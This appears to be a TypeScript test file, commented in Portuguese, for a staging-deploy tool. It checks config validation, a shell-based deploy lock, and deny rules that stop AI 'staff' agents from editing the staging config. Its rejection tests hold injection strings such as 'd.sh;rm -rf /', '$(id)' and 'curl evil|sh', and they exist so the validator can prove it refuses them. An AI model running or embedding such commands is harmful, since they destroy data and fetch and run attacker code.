import { execFile, spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { staffMayPost } from '../server/apiPolicy';
import type { StaffProfile } from '../shared/model';
import { renderFicha, secretDenyRules, type FichaContext } from '../server/staff/ficha';
import { STAGING_BUSY, STAGING_NO_TIMEOUT, lockNameOf, lockTtlSec, markerOf, parseStagingOutput, stagingSshMs, stagingScript, wrapSh } from '../server/staff/stagingScript';
import { ProjectStaging, STAGING_FILE, StagingInput, readStaging, type StagingConfig } from '../server/stagingPolicy';
import { removeTempSync } from './support/tmp';

// O staging remoto: a config por projeto (stagingPolicy.ts) e o comando que vai ao VPS (stagingScript.ts, o lock). O `staging_subir` ponta a ponta fica em sshMcp.test.ts.

const SHA = 'a'.repeat(40);
const CFG = {
  connection: 'stg',
  deployScript: '/srv/app/deploy.sh',
  url: 'https://stg.example.com',
  health: { url: 'https://stg.example.com/health' },
  timeoutSec: 600,
  healthRetries: 6,
};

let base: string;
beforeAll(() => {
  base = fs.mkdtempSync(path.join(os.tmpdir(), 'myco-staging-'));
});
afterAll(() => removeTempSync(base));

describe('config do staging: validação', () => {
  it('aceita a config completa e põe os padrões', () => {
    const { timeoutSec: _t, healthRetries: _h, ...sem } = CFG;
    expect(StagingInput.parse(sem)).toMatchObject({ timeoutSec: 600, healthRetries: 6 });
  });

  it.each([
    ['script relativo', { deployScript: 'deploy.sh' }],
    ['script com espaço', { deployScript: '/srv/app/deploy.sh --x' }],
    ['script com ;', { deployScript: '/srv/app/d.sh;rm -rf /' }],
    ['script com ..', { deployScript: '/srv/../etc/x.sh' }],
    ['url com aspa', { url: "https://x.example.com/'; rm -rf /" }],
    ['url sem http', { url: 'ftp://x.example.com' }],
    ['saúde com url ruim', { health: { url: 'https://x.example.com/$(id)' } }],
    ['saúde com comando com quebra de linha', { health: { command: 'true\nrm -rf /' } }],
    ['saúde vazia', { health: { command: '  ' } }],
    ['saúde com os dois', { health: { url: 'https://x.example.com', command: 'true' } }],
    ['prazo curto', { timeoutSec: 5 }],
    ['prazo longo', { timeoutSec: 99_999 }],
    ['campo a mais', { extra: 1 }],
  ])('recusa: %s', (_n, over) => {
    expect(StagingInput.safeParse({ ...CFG, ...over }).success).toBe(false);
  });
});

describe('config do staging: arquivo por projeto', () => {
  const file = () => path.join(base, `staging-${Math.random().toString(36).slice(2)}.json`);

  it('grava, lê, renomeia a conexão e apaga; um projeto não mexe no outro', async () => {
    const f = file();
    const s = new ProjectStaging(f);
    expect(await s.get('p1')).toBeNull();
    await s.set('p1', StagingInput.parse(CFG));
    await s.set('p2', StagingInput.parse({ ...CFG, connection: 'outra' }));
    expect((await s.get('p1'))?.connection).toBe('stg');
    await s.renameConnection('p1', 'stg', 'stg2');
    expect((await s.get('p1'))?.connection).toBe('stg2');
    expect((await s.get('p2'))?.connection).toBe('outra');
    await s.renameConnection('p1', 'nao-existe', 'x'); // outra conexão: não mexe
    expect((await s.get('p1'))?.connection).toBe('stg2');
    expect(await s.remove('p1')).toBe(true);
    expect(await s.remove('p1')).toBe(false);
    expect(await s.get('p1')).toBeNull();
    expect(JSON.parse(fs.readFileSync(f, 'utf8')).version).toBe(1);
  });

  it('arquivo estragado, entrada à mão fora do formato ou com comando livre no lugar da saúde: sem staging (nunca roda por erro)', async () => {
    const f = file();
    fs.writeFileSync(f, '{ não é json');
    expect(await readStaging('p1', f)).toBeNull();
    fs.writeFileSync(f, JSON.stringify({ version: 1, projects: { p1: { ...CFG, deployScript: '/srv/x; curl evil|sh' } } }));
    expect(await readStaging('p1', f)).toBeNull();
    // gravar por cima de um arquivo estragado falha (as outras entradas estariam perdidas)
    fs.writeFileSync(f, '{ não é json');
    await expect(new ProjectStaging(f).set('p1', StagingInput.parse(CFG))).rejects.toThrow();
    expect(fs.readFileSync(f, 'utf8')).toBe('{ não é json');
  });
});

describe('comando do VPS: o que entra no texto', () => {
  const cfg = StagingInput.parse(CFG);
  const run = (over: Partial<Parameters<typeof stagingScript>[0]> = {}) => stagingScript({ cfg, sha: SHA, branch: 'feat/x', who: 'ana-1', nonce: 'n0nce', projectId: 'proj-1', ...over });

  it('chama só o script fixo com o SHA entre aspas simples', () => {
    const s = run();
    expect(s).toContain(`'/srv/app/deploy.sh' '${SHA}'`);
    expect(wrapSh(s).startsWith('exec /bin/sh -c \'')).toBe(true);
  });

  it('o comando de saúde com aspa simples não escapa do shell', () => {
    const s = run({ cfg: { ...cfg, health: { command: "echo 'oi'" } } });
    expect(s).toContain(`'echo '\\''oi'\\'''`);
  });

  it('o prazo do lock cobre o deploy e a saúde', () => {
    expect(run()).toContain(`-gt ${600 + 6 * 20 + 120}`);
  });

  it('saúde por comando: o prazo do lock reserva o pior caso da tentativa (60 s + 5 s do -k + 5 s de pausa)', () => {
    const porComando = { ...cfg, health: { command: 'echo ok' } };
    expect(lockTtlSec(porComando)).toBe(600 + 6 * 70 + 120);
    expect(run({ cfg: porComando })).toContain(`-gt ${600 + 6 * 70 + 120}`);
    // o ssh local termina antes de o lock poder ser tomado, nos dois tipos de saúde
    for (const c of [cfg, porComando]) expect(stagingSshMs(c) / 1000).toBeLessThan(lockTtlSec(c));
  });

  it('o lock padrão é um por projeto, com o id limpo para o shell', () => {
    expect(run()).toContain('d="$HOME/.myco-staging-proj-1.lock"');
    expect(run({ projectId: 'C--Users-x-My Co$(id)' })).toContain('d="$HOME/.myco-staging-C--Users-x-My_Co__id_.lock"');
    expect(run({ projectId: 'a' })).not.toBe(run({ projectId: 'b' }));
    expect(lockNameOf('x'.repeat(300)).length).toBeLessThan(140);
  });

  it('sem `timeout` no VPS recusa antes de tomar o lock', () => {
    const s = run();
    expect(s.indexOf('command -v timeout')).toBeLessThan(s.indexOf('mkdir'));
    expect(s).not.toContain('else /bin/sh'); // não há mais ramo que roda sem prazo
    expect(parseStagingOutput(`${markerOf('n0nce')} notimeout`, 'n0nce').noTimeout).toBe(true);
  });

  it('linha de resultado com outro nonce não conta: é saída do script', () => {
    const r = parseStagingOutput(`${markerOf('forjado')} deploy 0\nsaída\n${markerOf('n0nce')} deploy 3\n${markerOf('n0nce')} health 1 503`, 'n0nce');
    expect(r).toMatchObject({ deployExit: 3, health: 'falhou', healthCode: '503' });
    expect(r.output).toContain(markerOf('forjado'));
    expect(r.output).toContain('saída');
  });
});

describe('o funcionário não grava a config do staging', () => {
  const profile = { id: 'ada', name: 'Ada', role: 'Dev', projectId: 'p1', servers: ['stg'], agents: [], skills: [], knowledge: [], rules: [] } as unknown as StaffProfile;

  it('Edit e Write do arquivo ~/.myco/staging.json negados sempre', () => {
    const rules = secretDenyRules(profile);
    expect(STAGING_FILE.endsWith('staging.json')).toBe(true);
    expect(rules.some((r) => r.startsWith('Edit(') && r.endsWith('staging.json)'))).toBe(true);
    expect(rules.some((r) => r.startsWith('Write(') && r.endsWith('staging.json)'))).toBe(true);
  });

  it('as rotas de staging ficam fora da lista de POST dos funcionários', () => {
    for (const p of ['staging', 'staging/list', 'staging/delete']) expect(staffMayPost(`/api/projects/proj-1/${p}`), p).toBe(false);
  });

  it('a ficha dos dois motores tem a mesma linha do staging_subir', () => {
    const ctx = { company: 'Co', projectName: 'p', projectPath: '/p', managerNames: [], fichaPath: '.myco/staff/ada.md', memoryPath: '.myco/staff/ada.memory.md', mycoUrl: 'http://127.0.0.1:4848', servers: [{ name: 'stg', source: 'vps', protocol: 'ssh', host: 'h', remoteRoot: '/srv' }], ssh: { mcp: true, names: ['stg'], writable: [], root: false } } as unknown as FichaContext;
    const claude = renderFicha(profile, ctx);
    const codex = renderFicha({ ...profile, engine: 'codex' } as StaffProfile, ctx);
    expect(claude).toContain('`staging_subir`');
    expect(codex).toContain('`staging_subir`');
  });
});

// O lock de verdade, num `sh` (no Windows, o do Git for Windows). Pula sem `sh`.
const withTools = (c: string): NodeJS.ProcessEnv => ({ ...process.env, PATH: `${path.dirname(c)}${path.delimiter}${process.env.PATH ?? ''}` });
const sh = ['sh', 'C:\\Program Files\\Git\\usr\\bin\\sh.exe'].find((c) => spawnSync(c, ['-c', 'command -v mkdir find sed tr date timeout'], { encoding: 'utf8', env: withTools(c) }).status === 0) ?? null;
/** Caminho absoluto do `sh` (o `execFile` com PATH trocado não acha `sh` sem caminho: ENOENT). */
const shAbs = sh && path.isAbsolute(sh) ? sh : (process.env.PATH ?? '').split(path.delimiter).flatMap((d) => [path.join(d, 'sh'), path.join(d, 'sh.exe')]).concat(['/bin/sh']).find((p) => fs.existsSync(p)) ?? sh;
const posix = (p: string) => p.replace(/\\/g, '/');

describe.skipIf(!sh)('lock no VPS (rodando o comando de verdade)', () => {
  let n = 0;
  /** Uma pasta de lock e um script de deploy falso (`corpo` do shell), tudo fora do projeto. */
  function cenario(corpo: string, over: Partial<StagingConfig> = {}) {
    const dir = path.join(base, `lock-${++n}`);
    fs.mkdirSync(dir, { recursive: true });
    const deploy = path.join(dir, 'deploy.sh');
    fs.writeFileSync(deploy, `#!/bin/sh\n${corpo}\n`, { mode: 0o755 });
    fs.chmodSync(deploy, 0o755);
    const cfg = { ...StagingInput.parse({ ...CFG, health: { command: 'echo saudavel' } }), deployScript: posix(deploy), ...over } as StagingConfig;
    const lockDir = posix(path.join(dir, 'lock'));
    const roda = (who: string, nonce: string) =>
      new Promise<{ code: number; out: string }>((resolve) =>
        execFile(sh!, ['-c', stagingScript({ cfg, sha: SHA, branch: `feat/${who}`, who, nonce, projectId: 'proj-1', lockDir })], { timeout: 30_000, env: withTools(sh!) }, (err, stdout) =>
          resolve({ code: err ? Number((err as unknown as { code: number | string }).code) : 0, out: stdout }),
        ),
      );
    return { roda, lockDir, dir };
  }

  it('deploy ok, saúde ok e o lock some no fim', async () => {
    const c = cenario('echo "subindo $1"');
    const r = await c.roda('ana-1', 'aa11');
    const p = parseStagingOutput(r.out, 'aa11');
    expect(r.code).toBe(0);
    expect(p).toMatchObject({ deployExit: 0, health: 'ok', stolen: false });
    expect(p.output).toContain(`subindo ${SHA}`);
    expect(fs.existsSync(c.lockDir)).toBe(false);
  });

  it('segunda chamada simultânea recebe ocupado, com quem usa e desde quando; a primeira termina', async () => {
    const c = cenario('sleep 3; echo feito');
    const a = c.roda('ana-1', 'aa22');
    for (let i = 0; i < 100 && !fs.existsSync(path.join(c.lockDir, 'info')); i++) await new Promise((r) => setTimeout(r, 50));
    const b = await c.roda('beto-2', 'bb22');
    expect(b.code).toBe(STAGING_BUSY);
    const busy = parseStagingOutput(b.out, 'bb22').busy;
    expect(busy).toMatchObject({ who: 'ana-1', branch: 'feat/ana-1', sha: SHA });
    expect(Math.abs((busy?.since ?? 0) - Date.now() / 1000)).toBeLessThan(60);
    const first = parseStagingOutput((await a).out, 'aa22');
    expect(first).toMatchObject({ deployExit: 0, health: 'ok' });
    expect(fs.existsSync(c.lockDir)).toBe(false);
    // depois de solto, a próxima entra
    expect(parseStagingOutput((await c.roda('beto-2', 'bb23')).out, 'bb23').deployExit).toBe(0);
  }, 30_000);

  it('lock órfão (passou do prazo) é tomado; o lock novo (dentro do prazo) não', async () => {
    const c = cenario('echo ok');
    fs.mkdirSync(c.lockDir);
    const info = (t: number) => fs.writeFileSync(path.join(c.lockDir, 'info'), `${t}\nvelho-9\nfeat/velha\n${'b'.repeat(40)}\n`);
    info(Math.floor(Date.now() / 1000) - 100); // 100 s: dentro do prazo (840 s)
    expect(parseStagingOutput((await c.roda('ana-1', 'cc11')).out, 'cc11').busy?.who).toBe('velho-9');
    info(Math.floor(Date.now() / 1000) - 10_000); // órfão
    const p = parseStagingOutput((await c.roda('ana-1', 'cc12')).out, 'cc12');
    expect(p).toMatchObject({ stolen: true, deployExit: 0, health: 'ok' });
    expect(fs.existsSync(c.lockDir)).toBe(false);
  });

  it('lock tomado por outra sessão durante o deploy lento não é apagado pelo trap da primeira', async () => {
    const c = cenario('sleep 3; echo feito');
    const a = c.roda('ana-1', 'ff11');
    for (let i = 0; i < 100 && !fs.existsSync(path.join(c.lockDir, 'info')); i++) await new Promise((r) => setTimeout(r, 50));
    expect(fs.readFileSync(path.join(c.lockDir, 'info'), 'utf8').split('\n')[4]).toBe('ff11'); // o nonce de quem tem o lock
    // outra sessão tomou o lock como órfão e gravou o seu info
    fs.writeFileSync(path.join(c.lockDir, 'info'), `${Math.floor(Date.now() / 1000)}\nbeto-2\nfeat/b\n${'b'.repeat(40)}\nff22\n`);
    const first = parseStagingOutput((await a).out, 'ff11');
    expect(first).toMatchObject({ deployExit: 0, health: 'ok' });
    expect(fs.existsSync(c.lockDir)).toBe(true);
    expect(fs.readFileSync(path.join(c.lockDir, 'info'), 'utf8')).toContain('beto-2');
  }, 30_000);

  it('sem `timeout` no VPS: recusa com o código próprio, sem rodar o deploy nem criar o lock', async () => {
    const c = cenario('touch "$0.rodou"');
    const vazio = path.join(c.dir, 'bin-vazio');
    fs.mkdirSync(vazio);
    const out = await new Promise<{ code: number; out: string }>((resolve) =>
      execFile(shAbs!, ['-c', stagingScript({ cfg: StagingInput.parse({ ...CFG, health: { command: 'echo ok' } }), sha: SHA, branch: 'feat/x', who: 'ana-1', nonce: 'gg11', projectId: 'proj-1', lockDir: c.lockDir })], { timeout: 30_000, env: { ...process.env, PATH: vazio } }, (err, stdout) =>
        resolve({ code: err ? Number((err as unknown as { code: number | string }).code) : 0, out: stdout }),
      ),
    );
    expect(out.code).toBe(STAGING_NO_TIMEOUT);
    expect(parseStagingOutput(out.out, 'gg11').noTimeout).toBe(true);
    expect(fs.existsSync(c.lockDir)).toBe(false);
    expect(fs.existsSync(path.join(c.dir, 'deploy.sh.rodou'))).toBe(false);
  });

  it('deploy que falha: devolve o exit, não confere a saúde e solta o lock', async () => {
    const c = cenario('echo quebrou; exit 7');
    const r = await c.roda('ana-1', 'dd11');
    const p = parseStagingOutput(r.out, 'dd11');
    expect(p).toMatchObject({ deployExit: 7, health: 'nao-rodou' });
    expect(p.output).toContain('quebrou');
    expect(fs.existsSync(c.lockDir)).toBe(false);
  });

  it('saúde que falha: avisa, e o lock também é solto', async () => {
    const c = cenario('echo ok', { health: { command: 'echo doente; exit 1' }, healthRetries: 1 });
    const p = parseStagingOutput((await c.roda('ana-1', 'ee11')).out, 'ee11');
    expect(p).toMatchObject({ deployExit: 0, health: 'falhou', healthCode: '1' });
    expect(p.output).toContain('doente');
    expect(fs.existsSync(c.lockDir)).toBe(false);
  });
});
